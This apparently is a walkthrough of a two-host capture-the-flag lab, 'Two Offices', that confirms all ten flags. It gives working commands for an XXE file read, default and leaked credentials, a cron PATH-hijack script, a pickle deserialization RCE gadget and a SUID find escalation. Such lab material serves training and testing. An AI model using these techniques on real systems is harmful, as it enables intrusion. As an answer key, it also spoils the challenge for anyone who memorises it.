# Two Offices — live-platform walkthrough

All 10 flags confirmed end to end across both hosts (frontdesk,
publicly reachable; backoffice, reachable only from inside frontdesk).
One cosmetic bug found+fixed: `backoffice/entrypoint.sh` had a stale
comment ("Reachable only after the SUID-awk privesc") that named the
wrong binary — the Dockerfile actually sets SUID on `find`, not `awk`
(confirmed: `/usr/bin/awk` -> `mawk`, not SUID; `/usr/bin/find` is
`-rwsr-xr-x root`). No functional change, comment corrected to match
reality.

**Flag 1** — `GET /` (frontdesk).

**Flag 2** — weak default creds, no injection needed:
`POST /login` with `username=branch_staff&password=branch2024`.

**Flag 3 + clerk's SSH password** — classic XXE in `/import-schedule`
(must set `Content-Type: application/xml` or Flask parses the body as
a form and `request.data` is empty):
```
curl -X POST http://<host>:<web_port>/import-schedule -H "Content-Type: application/xml" \
  --data-binary '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///opt/frontdesk/secret/flag3.txt">]><root><name>&xxe;</name></root>'
# repeat with .../secret/creds.txt for clerk's SSH password (Cl3rk-Front2024!)
```

**Flag 4** — SSH as `clerk`/`<leaked password>`, `cat flag4.txt`.

**Flag 5 + fragment A** — PATH-hijack cron privesc: `/opt/admin/bin` is
world-writable and listed before `/usr/bin` in root's own cron PATH.
```
echo '#!/bin/bash
cp /root/secret/flag5.txt /tmp/flag5_out.txt
cp /root/secret/fragmentA.txt /tmp/fragA_out.txt
chmod 644 /tmp/flag5_out.txt /tmp/fragA_out.txt' > /opt/admin/bin/backup-helper
chmod +x /opt/admin/bin/backup-helper
# wait up to 60s for the next cron tick, then read both /tmp files
```

**Flag 6** — from frontdesk, `backoffice` resolves on the internal
Docker network: `curl http://backoffice:6000/`.

**Flags 7/8** — pickle deserialization RCE at `backoffice:6000/api/process`.
`pickle.loads` on attacker-controlled base64 input — build a
`__reduce__` gadget calling `subprocess.getoutput` (its *return value*
becomes the response body, unlike `os.system`/`os.popen` which only
leak an exit code or file-object repr):
```python
class Exploit:
    def __reduce__(self):
        return (subprocess.getoutput, ("cat /opt/backoffice/secret/flag7.txt /opt/backoffice/secret/flag8.txt",))
# base64(pickle.dumps(Exploit())) -> POST as data= to /api/process
```

**Flag 9 + fragment B** — same RCE, running as unprivileged `svc`;
escalate via SUID `find` (GTFOBins): `find /root/secret -maxdepth 0 -exec cat /root/secret/flag9.txt /root/secret/fragmentB.txt \;`.

**Flag 10** — `GET /final.enc` from frontdesk, decrypt with the two
recovered fragments concatenated (`fragmentA + fragmentB`) as the
passphrase:
```
python3 /opt/shared/flagcrypto.py decrypt "<fragmentA><fragmentB>" final.enc -
```

All 10 values cross-checked against the platform's HMAC formula —
exact match for every flag.
